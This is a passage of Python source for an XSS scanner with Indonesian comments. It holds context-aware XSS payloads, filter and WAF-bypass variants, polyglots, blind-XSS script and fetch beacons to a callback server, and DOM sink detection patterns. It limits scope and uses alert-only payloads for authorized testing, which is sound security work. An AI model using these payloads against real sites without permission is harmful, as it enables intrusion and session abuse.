#!/usr/bin/env python3
"""
HEMKEL XSS Hunter — context-aware reflected/stored/DOM XSS scanner.

Fungsional setara XSSTRON (cari XSS otomatis, GET + POST, PoC), tapi:
- CLI stdlib-only (jalan di Windows/Linux/macOS tanpa pip install),
- deteksi berbasis konteks refleksi (HTML/attr/script/comment/textarea/href),
  bukan asal tembak payload,
- verdict jujur: EXECUTION-CONFIRMED (browser) vs REFLECTION-CONFIRMED
  (payload verbatim di konteks executable) vs DOM-INDICATION (sink statis),
- scope terkunci ke host target (+ --scope), budget request, rate delay,
  crawl menghindari path logout/delete.

Hanya untuk target yang kamu punya izin uji (bug bounty scope / lab sendiri).
Payload bersifat benign: alert('<token>') — tidak mencuri data apa pun.
"""
from __future__ import annotations

import argparse
import base64
import copy
import html as html_mod
import http.cookiejar
import json
import os
import re
import secrets
import ssl
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass, field
from html.parser import HTMLParser
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

VERSION = "2.4.1"
MAX_BODY = 2_000_000
DANGEROUS_PATH = re.compile(r"(logout|signout|sign-out|delete|remove|destroy|drop)", re.I)
PROBE_CHARS = "'\"<>`=();{}/-:$ \n"


# ---------------------------------------------------------------- HTTP layer
@dataclass
class Response:
    url: str
    status: int
    body: str
    headers: dict = field(default_factory=dict)
    error: str | None = None


class ScopeRedirectHandler(urllib.request.HTTPRedirectHandler):
    def __init__(self, client: "Client"):
        self.client = client
        self.count = 0

    def redirect_request(self, req, fp, code, msg, headers, newurl):
        self.count += 1
        if self.count > 5 or not self.client.in_scope(newurl):
            return None
        return super().redirect_request(req, fp, code, msg, headers, newurl)


class Client:
    def __init__(self, scope_hosts: set[str], headers: dict, timeout: float,
                 delay: float, max_requests: int, insecure: bool,
                 cancel_event=None):
        self.scope_hosts = scope_hosts
        self.headers = headers
        self.timeout = timeout
        self.delay = delay
        self.max_requests = max_requests
        self.requests_made = 0
        self.budget_exhausted = False
        self.cancel_event = cancel_event  # threading.Event opsional (GUI Stop)
        self._ctx = (ssl._create_unverified_context() if insecure
                     else ssl.create_default_context())
        self.cookie_jar = http.cookiejar.CookieJar()  # sesi login otomatis

    @property
    def cancelled(self) -> bool:
        return bool(self.cancel_event and self.cancel_event.is_set())

    def in_scope(self, url: str) -> bool:
        try:
            host = urllib.parse.urlparse(url).netloc.lower()
        except ValueError:
            return False
        return host in self.scope_hosts or host.split(":")[0] in self.scope_hosts

    def request(self, method: str, url: str, data: dict | None = None,
                raw_body: bytes | None = None, content_type: str | None = None,
                extra_headers: dict | None = None) -> Response:
        if self.cancelled:
            return Response(url, 0, "", error="cancelled by user")
        if not self.in_scope(url):
            return Response(url, 0, "", error="out-of-scope (blocked)")
        if self.requests_made >= self.max_requests:
            self.budget_exhausted = True
            return Response(url, 0, "", error="request budget exhausted")
        if self.delay and self.requests_made:
            time.sleep(self.delay)
        self.requests_made += 1
        body = raw_body
        headers = dict(self.headers)
        if extra_headers:
            headers.update(extra_headers)
        if data is not None:
            body = urllib.parse.urlencode(data).encode()
            headers.setdefault("Content-Type", "application/x-www-form-urlencoded")
        if content_type:
            headers["Content-Type"] = content_type
        req = urllib.request.Request(url, data=body, headers=headers, method=method)
        opener = urllib.request.build_opener(
            ScopeRedirectHandler(self),
            urllib.request.HTTPCookieProcessor(self.cookie_jar),
            urllib.request.HTTPSHandler(context=self._ctx),
        )
        try:
            with opener.open(req, timeout=self.timeout) as resp:
                raw = resp.read(MAX_BODY)
                return Response(resp.geturl(), resp.status,
                                decode(raw, resp.headers.get_content_charset()),
                                dict(resp.headers.items()))
        except urllib.error.HTTPError as e:
            raw = e.read(MAX_BODY) if e.fp else b""
            hdrs = dict(e.headers.items()) if e.headers else {}
            return Response(e.geturl() or url, e.code, decode(raw, None), hdrs,
                            error=f"HTTP {e.code}")
        except Exception as e:  # DNS, TLS, timeout, redirect loop, ...
            return Response(url, 0, "", error=f"{type(e).__name__}: {e}")


def decode(raw: bytes, charset: str | None) -> str:
    for enc in (charset, "utf-8", "latin-1"):
        if enc:
            try:
                return raw.decode(enc, errors="replace")
            except (LookupError, UnicodeDecodeError):
                continue
    return raw.decode("utf-8", errors="replace")


# ------------------------------------------------------------- HTML parsing
@dataclass
class Form:
    page_url: str
    action: str
    method: str
    fields: dict  # name -> (type, value)


COMMON_HIDDEN_PARAMS = ["q", "query", "search", "keyword", "term", "input",
    "name", "title", "message", "comment", "redirect", "url", "next",
    "return", "callback", "lang", "theme", "debug", "test", "ref",
    "source", "file", "path", "template", "view", "sort", "filter",
    "category", "tag", "page", "id", "type", "mode", "action", "format",
    "data", "value", "author", "email", "username", "content"]
_Q = "[\"'\\x60]"
MINED_PARAM_RE = re.compile(
    r"(?:searchParams|URLSearchParams|params|query)\s*(?:\.get\(|\[)\s*"
    + _Q + r"([A-Za-z0-9_.-]{1,40})" + _Q
    + r"|(?:getParameter|getQueryParam|getParam|param)\s*\(\s*"
    + _Q + r"([A-Za-z0-9_.-]{1,40})" + _Q)
SCRIPT_URL_RE = re.compile(
    _Q + r"(https?://[^\"'\x60\s]+|/[^\"'\x60\s]*\?[^\"'\x60\s]+)" + _Q)


class PageParser(HTMLParser):
    def __init__(self, base_url: str):
        super().__init__(convert_charrefs=True)
        self.base_url = base_url
        self.links: list[str] = []
        self.forms: list[Form] = []
        self.orphan_inputs: list[tuple[str, str]] = []  # (name/id, type)
        self.scripts: list[str] = []       # inline script bodies
        self.script_srcs: list[str] = []
        self.param_urls: list[str] = []    # URL berparameter non-navigasi
        self._form: Form | None = None
        self._in_script = False
        self._script_buf: list[str] = []

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        # deep crawl: iframe/frame/embed/object/meta-refresh/data-*/
        # formaction adalah permukaan navigasi+parameter yang sering luput
        # (target XSS game hidup di iframe /level1/frame?query=1)
        for attr in ("src", "data", "formaction"):
            if tag in ("iframe", "frame", "embed", "object", "button",
                       "input") and a.get(attr):
                self.links.append(urllib.parse.urljoin(self.base_url, a[attr]))
        if tag in ("img", "script", "link") :
            for attr in ("src", "href"):
                if a.get(attr) and "?" in a[attr]:
                    self.param_urls.append(
                        urllib.parse.urljoin(self.base_url, a[attr]))
        if tag == "meta" and a.get("content"):
            m = re.search(r"url\s*=\s*([^;]+)", a["content"], re.I)
            if m:
                self.links.append(urllib.parse.urljoin(
                    self.base_url, m.group(1).strip(" \"'")))
            elif a["content"].startswith(("http://", "https://")):
                self.param_urls.append(a["content"])
        for name, value in a.items():
            if name.startswith("data-") and value and "?" in value \
                    and len(value) < 500:
                self.links.append(urllib.parse.urljoin(self.base_url, value))
        if tag in ("a", "area") and a.get("href"):
            self.links.append(urllib.parse.urljoin(self.base_url, a["href"]))
        elif tag == "form":
            action = urllib.parse.urljoin(self.base_url, a.get("action") or self.base_url)
            method = (a.get("method") or "GET").upper()
            self._form = Form(self.base_url, action, method, {})
            self.forms.append(self._form)
        elif tag in ("input", "textarea", "select") and self._form is not None and a.get("name"):
            self._form.fields[a["name"]] = (a.get("type", "text").lower(), a.get("value", ""))
        elif tag in ("input", "textarea", "select") and self._form is None \
                and (a.get("name") or a.get("id")):
            # input di luar form (SPA/JS-driven): tetap permukaan injeksi,
            # diuji sebagai parameter GET pada URL halaman
            self.orphan_inputs.append(
                (a.get("name") or a["id"], a.get("type", "text").lower()))
        elif a.get("contenteditable") in ("", "true") and (a.get("id") or a.get("name")):
            self.orphan_inputs.append((a.get("name") or a["id"], "contenteditable"))
        elif tag == "script":
            if a.get("src"):
                self.script_srcs.append(urllib.parse.urljoin(self.base_url, a["src"]))
            else:
                self._in_script = True
                self._script_buf = []

    def handle_endtag(self, tag):
        if tag == "form":
            self._form = None
        elif tag == "script" and self._in_script:
            self._in_script = False
            self.scripts.append("".join(self._script_buf))

    def handle_data(self, data):
        if self._in_script:
            self._script_buf.append(data)


# -------------------------------------------------------- context detection
def classify_context(body: str, idx: int) -> tuple[str, str | None]:
    """Return (context, attr_name). Contexts: html_text, comment, script_*,
    textarea, title, style, attr_double, attr_single, attr_unquoted, tag."""
    prefix = body[:idx]
    if prefix.rfind("<!--") > prefix.rfind("-->"):
        return "comment", None
    # raw-text elements: latest unclosed opener wins
    best: tuple[int, str, int] | None = None
    for tag in ("script", "style", "textarea", "title"):
        for m in re.finditer(rf"<{tag}\b[^>]*>", prefix, re.I):
            if re.search(rf"</{tag}\s*>", prefix[m.end():], re.I):
                continue
            if best is None or m.start() > best[0]:
                best = (m.start(), tag, m.end())
    if best:
        _, tag, content_start = best
        if tag != "script":
            return tag, None
        return "script_" + script_quote_state(body[content_start:idx]), None
    last_lt, last_gt = prefix.rfind("<"), prefix.rfind(">")
    if last_lt > last_gt:  # inside a tag
        tag_src = prefix[last_lt:]
        m = re.search(r"([\w-]+)\s*=\s*\"([^\"]*)$", tag_src)
        if m:
            return "attr_double", m.group(1).lower()
        m = re.search(r"([\w-]+)\s*=\s*'([^']*)$", tag_src)
        if m:
            return "attr_single", m.group(1).lower()
        m = re.search(r"([\w-]+)\s*=\s*([^\s\"'>]*)$", tag_src)
        if m:
            return "attr_unquoted", m.group(1).lower()
        return "tag", None
    return "html_text", None


def script_quote_state(src: str) -> str:
    """single|double|template|code|comment at end of src (approximation)."""
    state = "code"
    i = 0
    while i < len(src):
        c = src[i]
        nxt = src[i + 1] if i + 1 < len(src) else ""
        if state == "code":
            if c == "/" and nxt == "/":
                state = "line_comment"; i += 2; continue
            if c == "/" and nxt == "*":
                state = "block_comment"; i += 2; continue
            if c == "'":
                state = "single"
            elif c == '"':
                state = "double"
            elif c == "`":
                state = "template"
        elif state in ("single", "double", "template"):
            quote = {"single": "'", "double": '"', "template": "`"}[state]
            if c == "\\":
                i += 2; continue
            if c == quote:
                state = "code"
            elif c == "\n" and state != "template":
                state = "code"
        elif state == "line_comment" and c == "\n":
            state = "code"
        elif state == "block_comment" and c == "*" and nxt == "/":
            state = "code"; i += 2; continue
        i += 1
    return {"line_comment": "comment", "block_comment": "comment"}.get(state, state)


def probe_survivors(body: str, token: str) -> tuple[int, set[str]] | None:
    """Locate probe reflection; return (index, chars that survived verbatim)."""
    start_marker, end_marker = f"{token}START", f"END{token}"
    i = body.find(start_marker)
    if i == -1:
        j = body.find(token)
        return (j, set()) if j != -1 else None
    j = body.find(end_marker, i)
    segment = body[i + len(start_marker): j if j != -1 else i + 200]
    survived = {c for c in PROBE_CHARS if c in segment}
    return i, survived


# ------------------------------------------------------------------ payloads
def build_payloads(context: str, attr: str | None, survived: set[str],
                   token: str) -> list[tuple[str, bool]]:
    """[(payload, interaction_required)] ordered best-first. Benign alert(token)."""
    alert_q = f"alert('{token}')" if "'" in survived else f"alert(`{token}`)"
    alert_bare = f"alert(`{token}`)" if "`" in survived else "alert(1)"
    svg = f"<svg id={token} onload={alert_q}>"
    out: list[tuple[str, bool]] = []
    has = survived.__contains__

    if context in ("html_text", "json_value"):
        if has("<") and has(">"):
            out += [(svg, False), (f"<img src=x id={token} onerror={alert_q}>", False)]
    elif context == "comment":
        if has("-") and has(">") and has("<"):
            out.append((f"-->{svg}", False))
    elif context in ("textarea", "title", "style"):
        if has("<") and has(">") and has("/"):
            out.append((f"</{context}>{svg}", False))
    elif context == "script_single" and has("'"):
        out += [(f"';{alert_q};//{token}", False), (f"'-{alert_q}-'", False)]
    elif context == "script_double" and has('"'):
        out += [(f'";{alert_q};//{token}', False), (f'"-{alert_q}-"', False)]
    elif context == "script_template":
        if has("$") and has("{") and has("}"):
            out.append((f"${{{alert_q}}}", False))
        if has("`"):
            out.append((f"`;{alert_q};//{token}", False))
    elif context == "script_code":
        if has(";") or has("("):
            out += [(f";{alert_q};//{token}", False), (f"{alert_q}//{token}", False)]
    elif context == "script_comment":
        out += [(f"\n{alert_q}//{token}", False), (f"*/;{alert_q};//{token}", False)]
    elif context in ("attr_double", "attr_single"):
        quote = '"' if context == "attr_double" else "'"
        if has(quote) and has("<") and has(">"):
            out.append((f"{quote}>{svg}", False))
        if has(quote):
            out += [(f"{quote} autofocus onfocus={alert_q} x={quote}", False),
                    (f"{quote} onmouseover={alert_q} x={quote}", True)]
        if attr in ("href", "src", "action", "formaction") and has(":"):
            out.append((f"javascript:{alert_q}", True))
    elif context == "attr_unquoted":
        if has(" ") and has("="):
            out += [(f"x autofocus onfocus={alert_bare} id={token}", False),
                    (f"x onmouseover={alert_bare} id={token}", True)]
        if attr in ("href", "src", "action", "formaction") and has(":"):
            out.append((f"javascript:{alert_bare}", True))
    elif context == "tag":
        if has(" ") and has("="):
            out += [(f"x autofocus onfocus={alert_bare} id={token}", False),
                    (f"x onmouseover={alert_bare} id={token}", True)]
    return out[:3]


def waf_variants(context: str, attr: str | None,
                 token: str) -> list[tuple[str, bool, str]]:
    """Varian bypass filter/WAF: (payload, interaction, teknik).
    Semua benign alert/confirm(token). Dicoba hanya bila payload standar
    gagal terefleksi (atau probe diblokir), dibatasi jumlahnya per parameter."""
    a = f"alert('{token}')"
    html_variants = [
        (f"<SvG OnLoAd={a}>", False, "case-variation"),
        (f"<svg/onload={a}>", False, "slash-separator"),
        (f"<svg\tonload={a}>", False, "tab-separator"),
        (f"<details open ontoggle=confirm(`{token}`)>", False, "details-ontoggle+confirm+backtick"),
        (f"<select id={token} autofocus onfocus=confirm(1)>", False, "select-autofocus"),
        (f"<input id={token} autofocus onfocus=confirm(1)>", False, "input-autofocus"),
        (f"<svg><animate onbegin={a} attributeName=x dur=1s>", False, "svg-animate-onbegin"),
        (f"<math><mtext><mglyph><style><!--</style>"
         f"<img title=\"--><img src=1 onerror={a}>\">", False, "mxss-math-style"),
        (f"<iframe srcdoc=\"&lt;svg onload={a}&gt;\">", False, "iframe-srcdoc-entity"),
        (f"<body onload={a}>", False, "body-onload"),
        (f"<form><button formaction=javascript:{a} id={token}>x</button></form>",
         True, "formaction-javascript"),
        (f"<isindex type=image src=1 onerror={a} id={token}>", False, "isindex-onerror"),
        (f"<video><source onerror={a} id={token}>", False, "video-source-onerror"),
        (f"<audio src=x onerror={a} id={token}>", False, "audio-onerror"),
    ]
    script_variants = [
        (f"alert/**/('{token}')", False, "js-comment-separator"),
        (f"alert`{token}`", False, "tagged-template-alert"),
        (f"confirm('{token}')", False, "confirm-alternative"),
        (f"window['al'+'ert']('{token}')", False, "string-concat-function"),
        (f"\\u0061lert('{token}')", False, "unicode-escape-function"),
        (f"setTimeout(`alert('{token}')`)", False, "settimeout-string"),
        (f"[].constructor.constructor(`alert('{token}')`)()", False, "function-constructor"),
    ]
    out: list[tuple[str, bool, str]] = []
    if context in ("html_text", "json_value"):
        out = html_variants
    elif context == "comment":
        out = [(f"--!>{p}", i, "comment-breakout+" + t) for p, i, t in html_variants[:6]]
        out.append((f"--><details open ontoggle=confirm(`{token}`)>", False,
                    "comment+details-ontoggle"))
    elif context in ("textarea", "title", "style"):
        out = [(f"</{context.upper()}>{p}", i, "close-tag-case+" + t)
               for p, i, t in html_variants[:6]]
    elif context in ("script_single", "script_double", "script_template",
                     "script_code", "script_comment"):
        quote = {"script_single": "'", "script_double": '"',
                 "script_template": "`"}.get(context, "")
        for payload, inter, tech in script_variants:
            if context in ("script_single", "script_double"):
                # payload varian memakai quote sendiri; bungkus breakout aman:
                # tutup string, jalankan, komentari sisa
                core = payload.replace(f"'{token}'", f"`{token}`")
                out.append((f"{quote};{core};//{token}", inter, tech))
            elif context == "script_template":
                out.append((f"${{{payload}}}", inter, tech))
            else:
                out.append((f";{payload};//{token}", inter, tech))
    elif context in ("attr_double", "attr_single"):
        q = '"' if context == "attr_double" else "'"
        out = [
            (f"{q}/><svg/onload={a}>", False, "attr-slash-breakout"),
            (f"{q} autofocus onfocus=confirm(`{token}`) x={q}", False,
             "attr-autofocus-confirm-backtick"),
            (f"{q} onmouseover=alert&#40;`{token}`&#41; x={q}", True,
             "attr-entity-parens"),
            (f"{q}\nonmouseover={a} x={q}", True, "attr-newline-separator"),
            (f"{q}><details open ontoggle=confirm(`{token}`)>", False,
             "attr-details-ontoggle"),
        ]
        if attr in ("href", "src", "action", "formaction"):
            out += [
                (f"java\tscript:{a}", True, "javascript-uri-tab"),
                (f"&#106;avascript:{a}", True, "javascript-uri-entity"),
                ("data:text/html;base64," + base64.b64encode(
                    f"<svg onload={a}>".encode()).decode(), True,
                 "data-uri-base64"),
            ]
    elif context in ("attr_unquoted", "tag"):
        out = [
            (f"x\tautofocus\tonfocus=confirm(`{token}`) id={token}", False,
             "tab-separator-autofocus"),
            (f"x/autofocus/onfocus=confirm(`{token}`) id={token}", False,
             "slash-separator-autofocus"),
            (f"x onmouseover=alert&#40;`{token}`&#41; id={token}", True,
             "entity-parens"),
        ]
    # dedupe, cap agresif tapi terbatas (budget request tetap dijaga)
    seen, deduped = set(), []
    for p, i, t in out:
        if p not in seen:
            seen.add(p)
            deduped.append((p, i, t))
    return deduped[:14]


def polyglot_payloads(token: str) -> list[tuple[str, bool, str]]:
    """Polyglot multi-konteks (HTML/attr/script/comment/textarea sekaligus)."""
    a = f"alert('{token}')"
    return [
        (f"jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk={a} )//"
         f"%0D%0A%0d%0a//</stYle/</titLe/</teXtaRe/</scRipt/--!>\\x3csVg/"
         f"<sVg/oNloAd={a}//>\\x3e", True, "polyglot-brutelogic-style"),
        (f"'\"--></style></script><svg onload={a}>", False, "polyglot-close-all"),
        (f"</textarea></title></style></script><details open "
         f"ontoggle=confirm(`{token}`)>", False, "polyglot-details"),
        (f"';\";`--></script><svg/onload={a}>", False, "polyglot-quote-soup"),
        (f"${{{a}}}'-alert(`{token}`)-'\"-alert(`{token}`)-\"",
         False, "polyglot-js-expr"),
    ]


def custom_payloads(templates: list[str], token: str) -> list[tuple[str, bool, str]]:
    out = []
    for tpl in (templates or [])[:20]:
        tpl = tpl.strip()
        if tpl and len(tpl) <= 2000:
            out.append((tpl.replace("{TOKEN}", token), False, "custom-user-payload"))
    return out


def blind_urls(template: str, token: str) -> tuple[str, str]:
    """(script_url, hit_url) dari template callback user.
    Template boleh berisi {TOKEN}, atau base URL callback server bawaan."""
    template = template.strip()
    if "{TOKEN}" in template:
        script_url = template.replace("{TOKEN}", token)
        hit_url = script_url + ("&" if "?" in script_url else "?") + "via=img"
        return script_url, hit_url
    base = template.rstrip("/")
    return f"{base}/c/{token}.js", f"{base}/hit/{token}?via=img"


def blind_payloads(context: str, attr: str | None, template: str,
                   token: str) -> list[tuple[str, bool, str]]:
    """Payload blind XSS benign: muat script callback + beacon img.
    Callback hanya mencatat token/domain/title — TIDAK mencuri cookie/data."""
    script_url, hit_url = blind_urls(template, token)
    script_tag = f"<script src={script_url}></script>"
    img_tag = f"<img src=\"{hit_url}\" style=display:none>"
    js_fetch = f"fetch('{hit_url.replace('via=img', 'via=js')}')"
    if context in ("html_text", "json_value", "unknown"):
        return [(script_tag + img_tag, False, "blind-script+img-beacon"),
                (f"<svg><script href={script_url}></script></svg>", False,
                 "blind-svg-script")]
    if context == "comment":
        return [(f"-->{script_tag}{img_tag}", False, "blind-comment-breakout")]
    if context in ("textarea", "title", "style"):
        return [(f"</{context}>{script_tag}{img_tag}", False, "blind-close-tag")]
    if context in ("attr_double", "attr_single"):
        q = '"' if context == "attr_double" else "'"
        out = [(f"{q}>{script_tag}{img_tag}", False, "blind-attr-breakout")]
        if attr in ("href", "src", "action", "formaction"):
            out.append((f"javascript:{js_fetch}", True, "blind-javascript-uri"))
        return out
    if context in ("script_single", "script_double"):
        q = "'" if context == "script_single" else '"'
        return [(f"{q};{js_fetch};//{token}", False, "blind-js-fetch"),
                (f"{q};document.write('{script_tag}');//{token}", False,
                 "blind-js-document-write")]
    if context == "script_template":
        return [(f"${{{js_fetch}}}", False, "blind-template-fetch")]
    if context in ("script_code", "script_comment"):
        return [(f";{js_fetch};//{token}", False, "blind-js-fetch")]
    if context in ("attr_unquoted", "tag"):
        return [(f"x autofocus onfocus={js_fetch} id={token}", False,
                 "blind-autofocus-fetch")]
    return [(script_tag + img_tag, False, "blind-generic")]


def fuzzy_reflected(body: str, payload: str, token: str) -> str | None:
    """'verbatim' | 'case-normalized' | 'variant-normalized' | None.
    Variant-normalized untuk payload bypass yang dinormalisasi server/WAF
    (case/spasi berubah) tapi struktur executable + token tetap utuh.
    Refleksi ter-encode (&lt;svg...) secara eksplisit ditolak."""
    if payload in body:
        return "verbatim"
    if payload.lower() in body.lower():
        return "case-normalized"
    if token not in body:
        return None
    # variant-normalized HANYA untuk perubahan case/whitespace: urutan
    # karakter inti payload (tanpa whitespace, lowercase) harus utuh raw.
    # Marker kata saja tidak cukup — refleksi ter-encode/percent-encoded
    # mengandung kata yang sama tapi mati secara executable.
    core = re.sub(r"\s+", "", payload.lower())
    if len(core) < 8:
        return None
    lower = body.lower()
    start = 0
    while True:
        idx = lower.find(token.lower(), start)
        if idx == -1:
            return None
        span = len(payload) + 200
        window = lower[max(0, idx - span): idx + len(token) + span]
        # refleksi ter-encode: &lt;tag ... token tanpa '<' raw di antaranya
        # (tag struktural halaman seperti <body> di luar refleksi tidak
        # boleh mengalahkan guard ini)
        before = lower[max(0, idx - 220): idx]
        enc_at = before.rfind("&lt;")
        if "&lt;" not in payload.lower() and enc_at != -1 \
                and "<" not in before[enc_at:]:
            start = idx + len(token)
            continue
        # payload entity (srcdoc) yang ikut ter-escape jadi &amp;lt; = mati
        damp_at = before.rfind("&amp;lt;")
        if damp_at != -1 and "<" not in before[damp_at:]:
            start = idx + len(token)
            continue
        first_tag = re.search(r"<\s*/?\s*([a-z][\w-]*)", payload, re.I)
        if first_tag:
            tag = first_tag.group(1).lower()
            if f"&lt;{tag}" in window and f"<{tag}" not in window:
                start = idx + len(token)
                continue
            # struktur payload hanya percent/entity-encoded = teks mati,
            # bukan executable (kasus double-encode di endpoint aman)
            if any(enc in window for enc in ("%3c", "&#x3c;", "&#60;")) \
                    and f"<{tag}" not in window:
                start = idx + len(token)
                continue
        if "&quot;" in before[-40:] and payload[:1] in ("\"", "'"):
            start = idx + len(token)
            continue
        if core in re.sub(r"\s+", "", window):
            return "variant-normalized"
        start = idx + len(token)


# ---------------------------------------------------------------- DOM checks
DOM_SOURCE_PATTERNS = [
    ("location.hash", r"location\.hash"),
    ("location.search", r"location\.search"),
    ("location.href", r"location\.href"),
    ("location.pathname", r"location\.pathname"),
    ("document.URL", r"document\.(URL|documentURI|baseURI)"),
    ("document.referrer", r"document\.referrer"),
    ("document.cookie", r"document\.cookie"),
    ("window.name", r"window\.name"),
    ("postMessage event.data", r"(event|e|msg|message)\.data\b"),
    ("localStorage", r"localStorage\.(getItem|\[)"),
    ("sessionStorage", r"sessionStorage\.(getItem|\[)"),
    ("URLSearchParams", r"URLSearchParams"),
    ("history.state", r"history\.state"),
    ("document.location", r"document\.location"),
]
DOM_SINK_PATTERNS = [
    ("innerHTML", r"\.innerHTML\s*\+?="),
    ("outerHTML", r"\.outerHTML\s*\+?="),
    ("document.write", r"document\.write(ln)?\s*\("),
    ("insertAdjacentHTML", r"insertAdjacentHTML\s*\("),
    ("eval", r"\beval\s*\("),
    ("Function constructor", r"\bFunction\s*\("),
    ("setTimeout string", r"setTimeout\s*\(\s*['\"`]"),
    ("setInterval string", r"setInterval\s*\(\s*['\"`]"),
    ("srcdoc", r"\.srcdoc\s*="),
    ("jQuery html()", r"\.(html|append|prepend|after|before|replaceWith)\s*\("),
    ("jQuery $() html", r"(jQuery|\$)\s*\(\s*[^)]*\+"),
    ("createContextualFragment", r"createContextualFragment\s*\("),
    ("DOMParser text/html", r"parseFromString\s*\([^)]*text/html"),
    ("setAttribute href/src/on*", r"setAttribute\s*\(\s*['\"](href|src|action|on\w+)['\"]"),
    ("location assignment", r"(window\.)?location(\.href)?\s*=[^=]"),
    ("location.assign/replace", r"location\.(assign|replace)\s*\("),
    ("window.open", r"window\.open\s*\("),
    ("document.domain", r"document\.domain\s*="),
    ("React dangerouslySetInnerHTML", r"dangerouslySetInnerHTML"),
    ("Angular bypassSecurityTrustHtml", r"bypassSecurityTrust(Html|Script|Url)"),
    ("Vue v-html", r"v-html\s*="),
    ("Svelte {@html", r"\{@html"),
    ("Angular [innerHTML]", r"\[innerHTML\]\s*="),
]
DOM_SOURCES = re.compile("|".join(f"({p})" for _, p in DOM_SOURCE_PATTERNS))
DOM_SINKS = re.compile("|".join(f"({p})" for _, p in DOM_SINK_PATTERNS))
DOM_SANITIZER = re.compile(
    r"(DOMPurify\.sanitize|sanitizeHtml|escapeHtml|escapeHTML|"
    r"textContent\s*=|createTextNode)", re.I)


def _dom_payload_hint(source: str) -> str:
    if "hash" in source:
        return "#<svg onload=alert('TOKEN')>"
    if "search" in source or "URLSearchParams" in source:
        return "?q=<svg onload=alert('TOKEN')>  (nama param sesuaikan)"
    if "postMessage" in source:
        return ("targetWindow.postMessage('<svg onload=alert(\\'TOKEN\\')>', '*') "
                "dari origin lain")
    if "Storage" in source:
        return ("set item storage berisi <svg onload=alert('TOKEN')> lalu reload "
                "(stored DOM)")
    if "referrer" in source or "window.name" in source:
        return "<svg onload=alert('TOKEN')> via referrer/window.name dari halaman penyerang"
    return "<svg onload=alert('TOKEN')>  (sesuaikan source-nya)"


def dom_indications(page_url: str, scripts: list[str],
                    html_body: str = "") -> list[dict]:
    findings: list[dict] = []
    seen: set[tuple] = set()

    def add(source, sink, snippet, confidence, sanitizer, note=""):
        key = (page_url, source, sink)
        if key in seen:
            return
        seen.add(key)
        findings.append({
            "verdict": "DOM-INDICATION",
            "type": "dom",
            "method": "GET",
            "url": page_url,
            "param": None,
            "context": f"dom[{confidence}]",
            "payload": _dom_payload_hint(source),
            "interaction_required": False,
            "browser_execution": "not_tested",
            "severity_candidate": (
                f"Suspected ({confidence} confidence) — buktikan manual di browser"
                + ("; sanitizer terdeteksi, mungkin aman" if sanitizer else "")),
            "evidence": {
                "source": source, "sink": sink, "confidence": confidence,
                "sanitizer_present": sanitizer,
                "snippet": " ".join(snippet.split())[:220],
                "note": note,
            },
            "reproduction": f"Buka {page_url}, masukkan payload lewat "
                            f"{source}, cek dialog alert muncul.",
        })

    for script in scripts:
        sanitizer = bool(DOM_SANITIZER.search(script))
        # variabel ter-taint sederhana: var x = <source...>;
        tainted: dict[str, str] = {}
        for m in re.finditer(r"(?:var|let|const)?\s*([A-Za-z_$][\w$]*)\s*=\s*([^;]{0,200});",
                             script):
            for name, pat in DOM_SOURCE_PATTERNS:
                if re.search(pat, m.group(2)):
                    tainted[m.group(1)] = name
                    break
        sources_in_script = [name for name, pat in DOM_SOURCE_PATTERNS
                             if re.search(pat, script)]
        sink_hits = 0
        for sink_name, sink_pat in DOM_SINK_PATTERNS:
            for m in re.finditer(sink_pat, script):
                if sink_hits >= 6:
                    break
                stmt = script[m.start(): m.start() + 260].split(";")[0]
                source, confidence = None, None
                for name, pat in DOM_SOURCE_PATTERNS:  # source langsung di sink
                    if re.search(pat, stmt):
                        source, confidence = name, "high"
                        break
                if not source:  # variabel ter-taint masuk sink
                    for var, name in tainted.items():
                        if re.search(rf"\b{re.escape(var)}\b", stmt):
                            source, confidence = name, "high"
                            break
                if not source and sources_in_script:
                    source, confidence = sources_in_script[0], "medium"
                if not source:
                    continue
                if sanitizer and confidence == "high":
                    confidence = "medium"
                sink_hits += 1
                add(source, sink_name,
                    script[max(0, m.start() - 60): m.end() + 120],
                    confidence, sanitizer)
        # postMessage tanpa cek origin + ada sink di script yang sama
        for m in re.finditer(r"(addEventListener\s*\(\s*['\"]message['\"]|"
                             r"\bonmessage\s*=)", script):
            handler = script[m.start(): m.start() + 700]
            if "origin" not in handler and DOM_SINKS.search(script):
                add("postMessage event.data", "message handler tanpa origin check",
                    handler[:220], "medium", sanitizer,
                    "handler tidak memeriksa event.origin di 700 char pertama")
    # pola framework di HTML mentah
    for sink_name, sink_pat in DOM_SINK_PATTERNS:
        if sink_name.startswith(("React", "Vue", "Svelte", "Angular")):
            m = re.search(sink_pat, html_body or "")
            if m:
                add("framework binding (data aplikasi)", sink_name,
                    html_body[max(0, m.start() - 60): m.end() + 120],
                    "low", bool(DOM_SANITIZER.search(html_body or "")),
                    "perlu telusuri data apa yang masuk binding ini")
    return findings


def discover_api_endpoints(scripts: list[str]) -> list[str]:
    """Endpoint fetch/axios/ajax/XHR dari JS — kandidat parameter JSON API."""
    found: list[str] = []
    patterns = [
        r"""(?:fetch|axios\.(?:get|post|put|patch|delete))\s*\(\s*['"`]([^'"`]+)['"`]""",
        r"""\$\.ajax\s*\(\s*\{[^}]*url\s*:\s*['"`]([^'"`]+)['"`]""",
        r"""\.open\s*\(\s*['"](?:GET|POST|PUT|PATCH|DELETE)['"]\s*,\s*['"`]([^'"`]+)['"`]""",
    ]
    for script in scripts:
        for pat in patterns:
            for m in re.finditer(pat, script):
                url = m.group(1)
                if url.startswith(("/", "http://", "https://")) and url not in found:
                    found.append(url)
    return found[:20]


# ------------------------------------------------------------------- scanner
CSRF_FIELD = re.compile(r"(csrf|xsrf|authenticity|_token|nonce|verification)", re.I)
HEADER_XSS_DEFAULT = ["User-Agent", "Referer", "X-Forwarded-For",
                      "X-Forwarded-Host", "X-Original-URL", "Accept-Language"]


@dataclass
class Target:
    method: str
    url: str                 # GET: full url; POST: action url
    param: str
    base_params: dict        # other params/fields with default values
    page_url: str            # where it was found (for stored check)
    kind: str = "form"       # form | json | header
    origin: str = "explicit"  # explicit | hidden (wordlist/mining)
    json_template: object = None
    json_path: tuple = ()

    def key(self):
        p = urllib.parse.urlparse(self.url)
        return (self.kind, self.method, p.scheme, p.netloc, p.path, self.param)


def json_leaf_paths(obj, path=()):
    """[(path_tuple, display_name)] untuk semua leaf string/number/bool."""
    out = []
    if isinstance(obj, dict):
